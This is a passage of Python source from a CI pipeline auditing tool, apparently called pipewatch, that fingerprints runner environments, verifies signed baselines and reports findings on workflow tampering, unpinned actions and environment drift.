def _redact_url_userinfo(value: str) -> str:
    """scheme://user:password@host -> scheme://***@host."""
    return _URL_USERINFO_RE.sub(r"\1***@", value)


def _snapshot_salt(existing: Optional[Path] = None) -> str:
    """Stable salt for snapshot fingerprints.

    Derived from PIPEWATCH_HMAC_KEY when set (deterministic and secret);
    otherwise a random salt persisted inside the existing snapshot at
    `existing`, or a fresh one when there is none. Reusing the previous
    file's salt is what makes the same value match across runs.
    """
    key = os.environ.get("PIPEWATCH_HMAC_KEY")
    if key:
        return _hmac_mod.new(key.encode(), b"pipewatch-snapshot-salt",
                             hashlib.sha256).hexdigest()
    if existing is not None and existing.exists():
        try:
            data = json.loads(existing.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            data = None
        salt = data.get("fingerprint_salt") if isinstance(data, dict) else None
        if isinstance(salt, str) and re.fullmatch(r"[0-9a-f]{16,64}", salt):
            return salt
    return os.urandom(16).hex()


def _snapshot_env_value(name: str, value: str, salt: str = "") -> str:
    """What actually gets persisted for one env var.

    - URL userinfo is stripped first, so a DATABASE_URL password is never
      part of any stored fingerprint.
    - Allowlisted structural vars (PATH, LANG, ...) keep their text.
    - Everything else becomes a salted fingerprint: a changed value changes
      the fingerprint (drift is detectable) while the value itself is not
      recoverable in clear. The salt is HMAC-derived when PIPEWATCH_HMAC_KEY
      is set, otherwise persisted in the snapshot file and reused.

    Fingerprints are change detectors, not a secret vault: with a public
    salt a low-entropy secret could still be guessed offline.
    """
    redacted = _redact_url_userinfo(value)
    if _SAFE_ENV_VAR_RE.match(name):
        return redacted[:500]
    digest = _hmac_mod.new(
        salt.encode(),
        b"pipewatch-snapshot\0" + name.encode() + b"\0" + redacted.encode(),
        hashlib.sha256,
    ).hexdigest()[:32]
    return f"<sha256:{digest}>"


_STORED_ENV_MARKER_RE = re.compile(
    r"^<sha256:[0-9a-f]{8,64}>$|^<redacted>$|^<redacted:sha256:[0-9a-f]{8,64}>$")


def _display_env_value(name: str, value: str) -> str:
    """Never render a legacy raw snapshot value in evidence."""
    if _STORED_ENV_MARKER_RE.match(value):
        return value
    return "<redacted>"


def _atomic_write_text(path: Path, text: str, mode: int = 0o644) -> None:
    """Write via a temp file in the same directory, then os.replace().

    A concurrent reader sees either the old file or the complete new one,
    never a truncated intermediate state.
    """
    fd, tmp = tempfile.mkstemp(dir=str(path.parent), prefix=f".{path.name}.",
                              suffix=".tmp")
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            fd = -1  # fdopen owns it now
            fh.write(text)
            fh.flush()
            os.fsync(fh.fileno())
        os.chmod(tmp, mode)
        os.replace(tmp, path)
    finally:
        if fd >= 0:
            os.close(fd)
        try:
            os.unlink(tmp)
        except OSError:
            pass


def capture_snapshot(salt: Optional[str] = None) -> EnvSnapshot:
    if salt is None:
        salt = _snapshot_salt()
    return EnvSnapshot(
        timestamp=datetime.now(timezone.utc).isoformat(),
        environment={
            k: _snapshot_env_value(k, v, salt) for k, v in os.environ.items()
            if k not in _IGNORE_VARS
        },
        tool_versions={t: _tool_version(t) for t in _TRACKED_TOOLS},
        salt=salt,
    )


def save_snapshot(snap: EnvSnapshot, path: Path) -> None:
    payload = {"timestamp": snap.timestamp,
               "environment": snap.environment,
               "tool_versions": snap.tool_versions}
    if snap.salt:
        payload["fingerprint_salt"] = snap.salt
    # 0600: even fingerprinted, a snapshot is runner state, not public data.
    _atomic_write_text(path, json.dumps(payload, indent=2), mode=0o600)


def load_snapshot(path: Path) -> EnvSnapshot:
    try:
        d = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as e:
        _die(f"cannot read snapshot {path}: {e}")
    if not isinstance(d, dict):
        _die(f"snapshot {path} is not a JSON object")
    salt = d.get("fingerprint_salt")
    return EnvSnapshot(
        _as_str(d.get("timestamp")),
        {str(k): str(v) for k, v in _as_dict(d.get("environment")).items()},
        {str(k): (str(v) if v is not None else None)
         for k, v in _as_dict(d.get("tool_versions")).items()},
        salt if isinstance(salt, str) else None,
    )


def _is_fingerprint(value: str) -> bool:
    """True for a stored fingerprint/redaction marker rather than raw text."""
    return bool(_STORED_ENV_MARKER_RE.match(value))


def diff_snapshots(base: EnvSnapshot, cur: EnvSnapshot) -> EnvDiff:
    diff = EnvDiff()
    # Fingerprints are only comparable when both snapshots were made with the
    # same salt. Presence (new/removed) is still meaningful across salts;
    # value equality is not.
    salt_mismatch = (base.salt != cur.salt
                     and (base.salt is not None or cur.salt is not None))
    skipped = 0
    for k, v in cur.environment.items():
        if k not in base.environment:
            diff.new_vars[k] = v
        elif base.environment[k] != v:
            if salt_mismatch and (_is_fingerprint(base.environment[k])
                                  or _is_fingerprint(v)):
                skipped += 1
                continue
            diff.changed_vars[k] = (base.environment[k], v)
    diff.removed_vars = [k for k in base.environment if k not in cur.environment]
    if salt_mismatch:
        diff.warnings.append(
            "snapshots were fingerprinted with different salts; fingerprinted "
            "values cannot be compared (re-run with the same PIPEWATCH_HMAC_KEY "
            "or reuse the baseline snapshot's salt)")
    if skipped:
        diff.warnings.append(
            f"{skipped} fingerprinted variable(s) not compared because the salts differ")
    for tool in _TRACKED_TOOLS:
        old, new = base.tool_versions.get(tool), cur.tool_versions.get(tool)
        if old is None and new is not None:
            diff.new_tools.append(tool)
        elif old is not None and new is None:
            diff.removed_tools.append(tool)
        elif old != new and old is not None:
            diff.changed_tool_versions[tool] = (old, new)
    return diff


# ── tamper-evident baseline ───────────────────────────────────────────────────

_BASELINE_HMAC_VERSION = 2
_BASELINE_V2_DOMAIN = b"pipewatch-baseline-v2\0"


def _hmac_sign(commit: str, timestamp: str, key: str) -> str:
    """Legacy (v1) signature over commit+timestamp only.

    Kept only to verify existing baselines. It does not cover other fields of
    the baseline document, which is why v2 exists. It also does not by itself
    detect replay of an older signed baseline; at use time,
    _resolve_baseline_commit requires the commit to be an ancestor of HEAD.
    """
    msg = f"{commit}\n{timestamp}".encode()
    return _hmac_mod.new(key.encode(), msg, hashlib.sha256).hexdigest()


def _baseline_hmac_payload(data: dict) -> bytes:
    """Canonical bytes of the whole baseline document except its signature.

    Covers commit, timestamp, hmac_version and any field added later: an
    attacker cannot add, remove or alter a field without invalidating v2.
    """
    body = {k: v for k, v in data.items() if k != "hmac"}
    return json.dumps(body, sort_keys=True, separators=(",", ":"),
                      ensure_ascii=False).encode()


def _hmac_sign_v2(data: dict, key: str) -> str:
    return _hmac_mod.new(
        key.encode(), _BASELINE_V2_DOMAIN + _baseline_hmac_payload(data),
        hashlib.sha256).hexdigest()


def save_baseline(repo: Path, commit: str) -> None:
    if not _SHA_RE.match(commit):
        _die(f"refusing to store baseline {commit!r}: not a full commit SHA")
    commit = commit.lower()
    key = os.environ.get("PIPEWATCH_HMAC_KEY")
    if key:
        data = {
            "hmac_version": _BASELINE_HMAC_VERSION,
            "commit": commit,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        data["hmac"] = _hmac_sign_v2(data, key)
        text = json.dumps(data, sort_keys=True) + "\n"
    else:
        text = commit + "\n"
    _atomic_write_text(repo / _BASELINE_FILE, text)
    # Phase-1 rename migration: prompt removal of the legacy name so the
    # repository converges on pw.bsl. Reading the old name still works, but
    # a fresh write lands only on the new name.
    legacy = repo / _OLD_BASELINE_FILE
    if os.path.lexists(legacy):
        print("note: legacy baseline .pipewatch_baseline still present; "
              "rename it to pw.bsl (or remove it) — the new name now wins",
              file=sys.stderr)
    # A new baseline invalidates any old detached signature; keeping it would
    # guarantee the next load fails verification. Drop it and say so, so the
    # operator knows to re-sign.
    sig = repo / _BASELINE_SIG_FILE
    try:
        sig.unlink()
    except FileNotFoundError:
        pass
    except OSError as e:
        print(f"warning: could not remove stale signature {sig}: {e.strerror or e}",
              file=sys.stderr)
    else:
        print(f"note: removed stale signature {sig}; re-sign with `pipewatch sign`",
              file=sys.stderr)


def _read_bounded_regular(path: Path, max_bytes: int, label: str) -> bytes:
    """Read one regular file exactly once, bounded, never following a symlink.

    lstat comes first so a broken symlink, directory or FIFO is refused before
    any open (a FIFO would otherwise block); O_NOFOLLOW then stops the final
    component being swapped for a symlink, and the fstat of the open descriptor
    is compared with the earlier lstat (dev+inode) so an intermediate-directory
    swap is caught too. At most max_bytes+1 is read, and one byte over the cap
    is a refusal rather than a truncation.
    """
    try:
        before = path.lstat()
    except FileNotFoundError:
        _die(f"{label} {path} does not exist")
    except OSError as e:
        _die(f"cannot stat {label} {path}: {e.strerror or e}")
    if stat.S_ISLNK(before.st_mode):
        _die(f"{label} {path} is a symlink — refusing to follow it")
    if not stat.S_ISREG(before.st_mode):
        _die(f"{label} {path} is not a regular file")
    if before.st_size > max_bytes:
        _die(f"{label} {path} is implausibly large (limit {max_bytes} bytes)")
    fd = -1
    data = b""
    try:
        fd = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0)
                     | getattr(os, "O_NONBLOCK", 0))
        after = os.fstat(fd)
        if (before.st_dev, before.st_ino) != (after.st_dev, after.st_ino):
            _die(f"{label} {path} changed while it was being opened")
        if not stat.S_ISREG(after.st_mode):
            _die(f"{label} {path} is not a regular file")
        with os.fdopen(fd, "rb") as fh:
            fd = -1
            data = fh.read(max_bytes + 1)
    except OSError as e:
        _die(f"cannot read {label} {path}: {e.strerror or e}")
    finally:
        if fd >= 0:
            os.close(fd)
    if len(data) > max_bytes:
        _die(f"{label} {path} is implausibly large (limit {max_bytes} bytes)")
    return data


def _first_signer_principal(allowed_signers_text: str) -> Optional[str]:
    """First principal of the first usable allowed_signers line, or None.

    A line is `principal[,principal...] [options] keytype key [comment]`; the
    principal list is always the first whitespace-separated field. Comments
    and blank lines are skipped.
    """
    for line in allowed_signers_text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        principals = line.split()[0] if line.split() else ""
        first = principals.split(",")[0].strip()
        if first:
            return first
    return None


def _resolve_allowed_signers(repo: Path, explicit: Optional[str]) -> Optional[Path]:
    """The allowed-signers anchor to use, or None when none is configured.

    Precedence: --allowed-signers, then PIPEWATCH_ALLOWED_SIGNERS, then the
    repository's .github/allowed_signers when that file exists. An explicitly
    configured path is returned even when it does not exist, so a typo is a
    loud refusal instead of silently disabling signature checking.
    """
    raw = explicit or os.environ.get(_ALLOWED_SIGNERS_ENV)
    if raw:
        return Path(raw).expanduser()
    default = repo / _DEFAULT_ALLOWED_SIGNERS
    try:
        default.lstat()
    except OSError:
        return None
    return default


def _read_signature_file(path: Path) -> Optional[bytes]:
    """The detached signature bytes, or None when absent.

    Presence is decided with lstat, so a broken symlink counts as present and
    is refused by _read_bounded_regular instead of being treated as "no
    signature" (which would silently disable the check).
    """
    try:
        path.lstat()
    except FileNotFoundError:
        return None
    except OSError as e:
        _die(f"cannot stat baseline signature {path}: {e.strerror or e}")
    return _read_bounded_regular(path, _MAX_SIGNATURE_BYTES, "baseline signature")


def _ssh_keygen_path() -> str:
    exe = shutil.which("ssh-keygen")
    if not exe:
        _die(
            "baseline signature verification requires ssh-keygen, but it was "
            "not found on PATH. Install OpenSSH or remove the signature."
        )
    return exe


def _verify_ssh_signature(data: bytes, signature: bytes,
                          allowed_signers: bytes,
                          identity: str) -> tuple[bool, str]:
    """Verify one detached OpenSSH signature over `data`.

    The signed bytes go to ssh-keygen through stdin and the signature/anchor
    bytes we already read go through private temp files, so nothing is re-read
    from the repository between verification and parsing (no TOCTOU). Returns
    (ok, detail) and never raises for a bad signature.
    """
    exe = _ssh_keygen_path()
    tmpdir = tempfile.mkdtemp(prefix="pipewatch-sig-")
    try:
        sig_path = Path(tmpdir) / "baseline.sig"
        signers_path = Path(tmpdir) / "allowed_signers"
        sig_path.write_bytes(signature)
        signers_path.write_bytes(allowed_signers)
        try:
            r = subprocess.run(
                [exe, "-Y", "verify", "-f", str(signers_path),
                 "-I", identity, "-n", _SIGN_NAMESPACE, "-s", str(sig_path)],
                input=data, capture_output=True, timeout=30,
            )
        except (OSError, subprocess.SubprocessError) as e:
            return False, f"could not run ssh-keygen: {e}"
        if r.returncode == 0:
            return True, ""
        detail = (r.stderr or r.stdout or b"").decode("utf-8", "replace").strip()
        return False, detail[:300] or f"ssh-keygen exited {r.returncode}"
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


def _check_baseline_signature(
    repo: Path, bf: Path, raw: bytes, allowed_signers: Optional[str],
    signer_identity: Optional[str], require_signature: bool,
) -> bool:
    """Enforce the Ed25519 baseline policy for one already-read baseline.

    Returns True when a detached signature was verified. Fails closed (exit 2)
    when a signature exists but no anchor/signer can be resolved, when
    ssh-keygen is unavailable, or when verification fails. An anchor with no
    signature warns, or refuses under --require-signature.
    """
    sig_path = bf.with_name(bf.name + ".sig")
    sig = _read_signature_file(sig_path)
    anchor = _resolve_allowed_signers(repo, allowed_signers)
    if sig is None:
        if anchor is None:
            return False
        if require_signature:
            _die(
                f"baseline {bf} is not signed ({sig_path.name} is missing) and "
                "--require-signature is set. Create a signature with "
                "`pipewatch sign`."
            )
        print(
            f"warning: baseline {bf} is not signed ({sig_path.name} is "
            "missing); an allowed-signers anchor is configured. Use "
            "--require-signature to refuse unsigned baselines.",
            file=sys.stderr,
        )
        return False
    if anchor is None:
        _die(
            f"baseline signature {sig_path} is present but no allowed-signers "
            "anchor is configured (use --allowed-signers, set "
            f"{_ALLOWED_SIGNERS_ENV}, or add {_DEFAULT_ALLOWED_SIGNERS} to the "
            "repository)"
        )
    anchor_bytes = _read_bounded_regular(
        anchor, _MAX_ALLOWED_SIGNERS_BYTES, "allowed-signers anchor")
    identity = signer_identity or _first_signer_principal(
        anchor_bytes.decode("utf-8", errors="replace"))
    if not identity:
        _die(f"allowed-signers anchor {anchor} contains no principal to verify against")
    ok, detail = _verify_ssh_signature(raw, sig, anchor_bytes, identity)
    if not ok:
        _die(
            f"baseline signature verification failed for {sig_path}: {detail}. "
            "The baseline may have been tampered with, or the signature was "
            "made by a key/identity not listed in the allowed-signers anchor."
        )
    return True


def _resolve_baseline_path(repo: Path) -> Optional[Path]:
    """Resolve the baseline path with a Phase-1 rename migration.

    New path (`pw.bsl`) takes precedence; the old name (`.pipewatch_baseline`)
    still loads with a deprecation note so existing repositories keep working.
    Returns None when neither exists.
    """
    new_path = repo / _BASELINE_FILE
    if os.path.lexists(new_path):
        return new_path
    old_path = repo / _OLD_BASELINE_FILE
    if os.path.lexists(old_path):
        print("note: baseline renamed from .pipewatch_baseline to pw.bsl",
              file=sys.stderr)
        return old_path
    return None


def load_baseline(repo: Path, override: Optional[str],
                  allowed_signers: Optional[str] = None,
                  signer_identity: Optional[str] = None,
                  require_signature: bool = False) -> str:
    if override:
        return override
    bf = _resolve_baseline_path(repo)
    if bf is None:
        _die("no baseline set. Run `pipewatch baseline` first.")
    # One read: the same bytes are signature-verified and then parsed.
    raw = _read_bounded_regular(bf, _MAX_BASELINE_BYTES, "baseline file")
    sig_verified = _check_baseline_signature(
        repo, bf, raw, allowed_signers, signer_identity, require_signature)
    try:
        content = raw.decode("utf-8").strip()
    except UnicodeDecodeError:
        _die(f"baseline file {bf} is not valid UTF-8")
    if not content:
        _die(f"baseline file {bf} is empty")
    try:
        data = json.loads(content)
    except json.JSONDecodeError:
        data = None
    key = os.environ.get("PIPEWATCH_HMAC_KEY")
    if isinstance(data, dict):
        commit = data.get("commit")
        if not isinstance(commit, str):
            _die(f"baseline file {bf} is malformed: 'commit' is not a string")
        if key:
            version = data.get("hmac_version", 1)
            if version == _BASELINE_HMAC_VERSION:
                expected = _hmac_sign_v2(data, key)
            elif version == 1:
                expected = _hmac_sign(commit, _as_str(data.get("timestamp")), key)
                if not sig_verified:
                    print(
                        "warning: baseline uses legacy HMAC v1, which does not "
                        "authenticate the whole baseline document. Re-sign with "
                        "`pipewatch baseline` to upgrade to v2.",
                        file=sys.stderr,
                    )
            else:
                _die(f"unsupported baseline HMAC version {version!r}")
            if not _hmac_mod.compare_digest(expected, _as_str(data.get("hmac"))):
                _die(
                    "baseline HMAC verification failed — the baseline file may "
                    "have been tampered with, or it was signed with a different key."
                )
        elif sig_verified and "hmac" in data:
            # Ed25519 is the stronger, anchored evidence; the legacy HMAC can
            # no longer be checked without the key, so it is advisory only.
            print(
                "warning: baseline carries a legacy HMAC but PIPEWATCH_HMAC_KEY "
                "is not set; only the Ed25519 signature was verified.",
                file=sys.stderr,
            )
        return commit
    # Plain-text format (backward compat) — refuse if HMAC signing is
    # configured, because an attacker could have replaced a signed JSON
    # baseline with a raw SHA to bypass HMAC verification entirely. A verified
    # Ed25519 signature already authenticates these exact bytes, so with one
    # the HMAC absence is advisory instead.
    if key:
        if not sig_verified:
            _die(
                "PIPEWATCH_HMAC_KEY is set but the baseline file is not in "
                "signed JSON format — refusing to proceed. Re-run `pipewatch baseline` "
                "with the key set to create a fresh signed baseline."
            )
        print(
            "warning: PIPEWATCH_HMAC_KEY is set but the plain-text baseline has "
            "no HMAC to check; the Ed25519 signature was verified.",
            file=sys.stderr,
        )
    return content  # unsigned plain-text baseline accepted only when no key is configured


def _require_full_commit(repo: Path, raw: str) -> str:
    """Validate a user-supplied --commit value: full SHA, existing commit."""
    raw = raw.strip()
    if not _SHA_RE.match(raw):
        _die("--commit must be a full 40- or 64-character hex commit SHA")
    r = subprocess.run(["git", "rev-parse", "--verify", "--quiet", f"{raw}^{{commit}}"],
                       cwd=repo, capture_output=True, text=True,
                       encoding="utf-8", errors="replace")
    sha = r.stdout.strip()
    if r.returncode != 0 or not _SHA_RE.match(sha):
        _die(f"--commit {raw} is not a commit in this repository")
    return sha


def _is_shallow_repo(repo: Path) -> bool:
    r = subprocess.run(["git", "rev-parse", "--is-shallow-repository"],
                       cwd=repo, capture_output=True, text=True)
    return r.returncode == 0 and r.stdout.strip() == "true"


def _shallow_hint(repo: Path) -> str:
    if _is_shallow_repo(repo):
        return (" (this is a shallow clone: history before the clone boundary "
                "is missing, so ancestry cannot be checked; run "
                "`git fetch --unshallow`)")
    return ""


def _resolve_baseline_commit(repo: Path, raw: str) -> str:
    """Turn baseline content into a verified full commit SHA.

    Rejects anything that is not hex before it can reach git's argument
    parser, then requires the commit to be an ancestor of HEAD so a
    replayed/older baseline from another history cannot be used to suppress
    findings. A shallow clone gets an explicit hint instead of a bare
    "not an ancestor" error.
    """
    raw = raw.strip()
    if not _HEX_RE.match(raw):
        _die("baseline is not a hexadecimal commit SHA")
    r = subprocess.run(["git", "rev-parse", "--verify", "--quiet", f"{raw}^{{commit}}"],
                       cwd=repo, capture_output=True, text=True,
                       encoding="utf-8", errors="replace")
    sha = r.stdout.strip()
    if r.returncode != 0 or not _SHA_RE.match(sha):
        _die(f"baseline commit {raw} does not exist in this repository"
             f"{_shallow_hint(repo)}")
    ancestor = subprocess.run(["git", "merge-base", "--is-ancestor", sha, "HEAD"],
                              cwd=repo, capture_output=True)
    if ancestor.returncode != 0:
        _die(
            f"baseline commit {sha} is not an ancestor of HEAD{_shallow_hint(repo)} "
            "— the baseline was replayed from another history or HEAD was "
            "rewritten. Re-run `pipewatch baseline` on the current branch."
        )
    return sha


# ── report ────────────────────────────────────────────────────────────────────

def _finding(fid, severity, category, title, description, location, evidence=""):
    loc = location or ""
    parts = loc.split("::")
    workflow = parts[0] if parts and parts[0] else None
    step = "::".join(parts[1:]) if len(parts) > 1 else None
    return {"id": fid, "severity": severity, "category": category,
            "title": title, "description": description,
            "location": location, "evidence": evidence,
            # native fields for dashboards (schema permits additionalProperties)
            "workflow": workflow, "step": step}


def _findings_from_diffs(
    diffs: list[FileDiff],
    explained_files: frozenset[str] = frozenset(),
) -> list[dict]:
    """Emit `pipeline-file-change` only as a fallback.

    Per the closed Section-1 category-reconciliation decision:
    `pipeline-file-change` fires for a tracked pipeline file that (a)
    genuinely changed from baseline and (b) has zero findings from any
    other pipewatch category referencing that same file in this same run
    — i.e. nothing more specific already explained the change. This
    includes the case where step-level diffing structurally can't run at
    all (unparseable YAML, an unrecognized job/step shape): that file
    trivially has zero specific findings, so it correctly falls into this
    fallback. `explained_files` is derived from the *raw* per-detector
    results (StepChange.path, PinningFinding.path, static-analysis
    locations) rather than from other findings' `location` text, because
    the pinning finding's `location` is a grouped, truncated (max-5)
    comma-list and can't be trusted as a complete file membership check.
    """
    out = []
    for i, d in enumerate(diffs, 1):
        if d.path in explained_files:
            continue
        out.append(_finding(
            f"PW-DIFF-{i:03d}",
            "MEDIUM",
            "pipeline-file-change",
            f"Pipeline file {d.status}: {d.path}",
            _pipeline_file_change_description(d),
            d.path, "".join(d.diff_lines[:50]),
        ))
    return out


def _pipeline_file_change_description(d: "FileDiff") -> str:
    """Distinguish, in prose only (never a separate category/severity),
    the two ways a file can land in the pipeline-file-change fallback:
    genuinely nothing-specific-matched, vs. step-level analysis couldn't
    even attempt to run on it (parse failure / unrecognized shape)."""
    if getattr(d, "parse_failed", False):
        return (
            f"'{d.path}' was {d.status} since baseline {d.baseline_commit}, and could "
            "not be parsed for step-level analysis (unparseable YAML or an unrecognized "
            "job/step shape). No specific finding could be produced because nothing "
            "could analyze it — this is reduced visibility, not evidence of malice, so "
            "severity is not escalated."
        )
    return (
        f"'{d.path}' was {d.status} since baseline {d.baseline_commit}, and no more "
        "specific detector (step fingerprinting, pinning, permissions, injection, "
        "pull_request_target misuse, runner drift) produced a finding referencing it "
        "this run."
    )


def _findings_from_steps(changes: list[StepChange]) -> list[dict]:
    out = []
    for i, c in enumerate(changes, 1):
        loc = f"{c.path}::{c.job}::step[{c.step_index}]"
        preview = f"  {c.step_preview}" if c.step_preview else ""
        if c.status == "modified":
            out.append(_finding(f"PW-STEP-{i:03d}", "HIGH", "workflow-step-tampering",
                f"Step fingerprint changed: {loc}",
                f"Step {c.step_index} in '{c.job}' changed — possible injected command or swapped action.",
                loc, f"baseline={c.baseline_fp}  current={c.current_fp}{preview}"))
        elif c.status == "added":
            out.append(_finding(f"PW-STEP-{i:03d}", "HIGH", "workflow-step-tampering",
                f"New step injected: {loc}",
                f"Step {c.step_index} in '{c.job}' of '{c.path}' did not exist at baseline.",
                loc, f"fingerprint={c.current_fp}{preview}"))
        else:
            desc = (
                f"Step {c.step_index} in '{c.job}' of '{c.path}' appears removed since "
                "baseline, but this is because the current version of the file could not "
                "be parsed as valid YAML — pipewatch cannot confirm whether the step was "
                "actually removed or the parser simply failed to read it. Treat as reduced "
                "visibility, not a confirmed removal; check the file's syntax directly."
                if c.parse_failed else
                f"Step {c.step_index} in '{c.job}' of '{c.path}' was removed since baseline."
            )
            out.append(_finding(f"PW-STEP-{i:03d}", "MEDIUM", "workflow-step-tampering",
                f"Step removed: {loc}",
                desc,
                loc, f"baseline_fp={c.baseline_fp}{preview}"))
    return out


def _findings_from_pinning(pinning: list[PinningFinding]) -> list[dict]:
    """One finding per unique action reference, listing all affected files and step count."""
    # Group by uses_ref so actions/checkout@v3 across 16 files → one finding.
    grouped: dict[str, list[PinningFinding]] = {}
    for p in pinning:
        grouped.setdefault(p.uses_ref, []).append(p)

    out = []
    for i, (ref, instances) in enumerate(sorted(grouped.items()), 1):
        affected_files = sorted(set(p.path for p in instances))
        step_count = len(instances)
        file_count = len(affected_files)
        file_list = ", ".join(affected_files[:5])
        if file_count > 5:
            file_list += f" … and {file_count - 5} more"
        out.append(_finding(
            f"PW-PIN-{i:03d}", "MEDIUM", "mutable-pin",
            f"Unpinned action: {ref}",
            f"'{ref}' is not pinned to an immutable reference (commit SHA, or "
            "OCI digest for docker:// images) — mutable tags can be silently "
            "overwritten by a supply-chain attacker. "
            f"Found in {step_count} step(s) across {file_count} file(s).",
            file_list,
            instances[0].recommendation,
        ))
    return out


def _findings_from_env(diff: EnvDiff) -> list[dict]:
    out, i = [], 1
    for var, val in diff.new_vars.items():
        out.append(_finding(f"PW-ENV-{i:03d}", "MEDIUM", "runner-drift",
            f"New environment variable: {var}",
            f"'{var}' present now but absent at baseline.",
            "runner", f"{var}={_display_env_value(var, val)[:80]}")); i += 1
    for var in diff.removed_vars:
        out.append(_finding(f"PW-ENV-{i:03d}", "LOW", "runner-drift",
            f"Environment variable removed: {var}", f"'{var}' absent now, present at baseline.",
            "runner")); i += 1
    for var, (old, new) in diff.changed_vars.items():
        out.append(_finding(f"PW-ENV-{i:03d}", "MEDIUM", "runner-drift",
            f"Environment variable changed: {var}",
            f"'{var}' changed — PATH changes can redirect tool execution.",
            "runner",
            f"baseline='{_display_env_value(var, old)[:60]}'  "
            f"current='{_display_env_value(var, new)[:60]}'")); i += 1
    for tool in diff.new_tools:
        out.append(_finding(f"PW-ENV-{i:03d}", "LOW", "runner-drift",
            f"New tool present: {tool}", f"'{tool}' installed now, absent at baseline.",
            "runner")); i += 1
    for tool in diff.removed_tools:
        out.append(_finding(f"PW-ENV-{i:03d}", "LOW", "runner-drift",
            f"Tool removed: {tool}", f"'{tool}' absent now, present at baseline.",
            "runner")); i += 1
    for tool, (old, new) in diff.changed_tool_versions.items():
        out.append(_finding(f"PW-ENV-{i:03d}", "LOW", "runner-drift",
            f"Tool version changed: {tool}", f"'{tool}' changed version between runs.",
            "runner", f"baseline='{old}'  current='{new}'")); i += 1
    return out


def build_report(findings: list[dict], repo: "str | Path", baseline: Optional[str],
                 warnings: Optional[list[str]] = None) -> dict:
    counts = {s: 0 for s in _SEV_ORDER}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    non_scored = sum(1 for f in findings if f.get("non_scored") is True)
    report = {
        "schema_version": "1.0",
        "tool": "pipewatch", "version": __version__,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "repo": str(repo),
        "findings": sorted(findings, key=lambda x: _SEV_ORDER.get(x["severity"], 99)),
        "summary": {"total": len(findings), **counts, "non_scored_count": non_scored},
    }
    # baseline_commit is `type: string` in the envelope schema — it must be
    # OMITTED when there is no baseline, not set to null. (pin-audit,
    # static, and the coverage-gap path all have no baseline.)
    if baseline:
        report["baseline_commit"] = baseline
    if warnings:
        report["warnings"] = list(warnings)
    return report


def _use_color() -> bool:
    return sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


def print_report(report: dict, verbose: bool = False) -> None:
    print(f"\npipewatch {report['version']}  {report['timestamp']}")
    print(f"repo:     {report['repo']}")
    if report.get("baseline_commit"):
        print(f"baseline: {report['baseline_commit']}")
    for warning in report.get("warnings", []):
        print(f"warning:  {warning}")
    print()
    if not report["findings"]:
        print("✓  No findings.\n")
        return
    color = _use_color()
    for f in report["findings"]:
        sev = f["severity"]
        if color:
            print(f"{_ANSI.get(sev, '')}[{sev}]{_ANSI['RESET']}  {f['id']}  {f['title']}")
        else:
            print(f"[{sev}]  {f['id']}  {f['title']}")
        if verbose:
            print(f"         {f['description']}")
            if f.get("evidence"):
                print(f"         evidence: {f['evidence'][:120]}")
        print()
    s = report["summary"]
    print("─" * 60)
    print(
        f"total={s['total']}  CRITICAL={s['CRITICAL']}  HIGH={s['HIGH']}  "
        f"MEDIUM={s['MEDIUM']}  LOW={s['LOW']}  INFO={s['INFO']}\n"
    )


def _exit_for_findings(findings: list[dict], fail_on: str) -> None:
    """Exit 1 only if a finding is at or above --fail-on severity.

    Tool-level errors exit 2 (see _die), so a CI consumer can distinguish
    'the audit found something' from 'the audit could not run'.
    """
    if fail_on == "none" or not findings:
        sys.exit(0)
    threshold = _SEV_ORDER.get(fail_on.upper(), _SEV_ORDER["INFO"])
    if any(_SEV_ORDER.get(f["severity"], 99) <= threshold for f in findings):
        sys.exit(_EXIT_FINDINGS)
    sys.exit(0)


# ── CLI ───────────────────────────────────────────────────────────────────────

def _repo(path: str) -> Path:
    p = Path(path).resolve()
    if not (p / ".git").exists():
        _die(f"{p} is not a git repository")
    return p


def _emit(report: dict, as_json: bool, verbose: bool) -> None:
    print(json.dumps(report, indent=2)) if as_json else print_report(report, verbose)


def _coverage_gap_report(repo: Path) -> dict:
    """Envelope for the never-evaluated repo: no baseline means nothing
    was compared, so the run is a coverage-gap (non_scored, fail-closed
    in the controller's gate), not a clean scan. `location` is the repo
    path — the thing that was not evaluated."""
    finding = _finding(
        "PW-GAP-001", "INFO", "coverage-gap",
        "No baseline configured — nothing was compared",
        "Run `pipewatch baseline` to record HEAD as the known-good reference, "
        "then re-run the audit.",
        str(repo),
    )
    finding["non_scored"] = True
    return build_report([finding], repo, None)


def _resolve_baseline(repo: Path, override: Optional[str], as_json: bool,
                      fail_on: str = "info",
                      allowed_signers: Optional[str] = None,
                      signer_identity: Optional[str] = None,
                      require_signature: bool = False) -> str:
    """load_baseline(), then verify it is a real full commit SHA and an
    ancestor of HEAD before any git command sees it.

    A repo with no baseline has never been evaluated, which is a
    coverage-gap finding under --json, not a bare stderr string (exit 1, or 0
    when --fail-on none explicitly asks for report-only). HMAC/Ed25519
    failures, malformed baselines and replayed/non-ancestor baselines still
    exit loudly in both modes (exit 2) — tamper suspicion must never be
    demoted to a coverage-gap finding.
    """
    if override or _resolve_baseline_path(repo) is not None:
        return _resolve_baseline_commit(repo, load_baseline(
            repo, override, allowed_signers=allowed_signers,
            signer_identity=signer_identity,
            require_signature=require_signature))
    if as_json:
        print("error: no baseline set. Run `pipewatch baseline` first.", file=sys.stderr)
        _emit(_coverage_gap_report(repo), True, False)
        sys.exit(0 if fail_on == "none" else _EXIT_FINDINGS)
    _die("no baseline set. Run `pipewatch baseline` first.")


def cmd_baseline(args):
    _reset_read_cache()
    repo = _repo(args.repo)
    commit = _require_full_commit(repo, args.commit) if args.commit else git_head(repo)
    save_baseline(repo, commit)
    signed = bool(os.environ.get("PIPEWATCH_HMAC_KEY"))
    suffix = " (HMAC-signed)" if signed else " (unsigned — set PIPEWATCH_HMAC_KEY to enable signing)"
    print(f"baseline → {commit}{suffix}")


def cmd_sign(args):
    """Create a detached OpenSSH (Ed25519) signature next to a file.

    The key is only ever passed to ssh-keygen by path; its contents are never
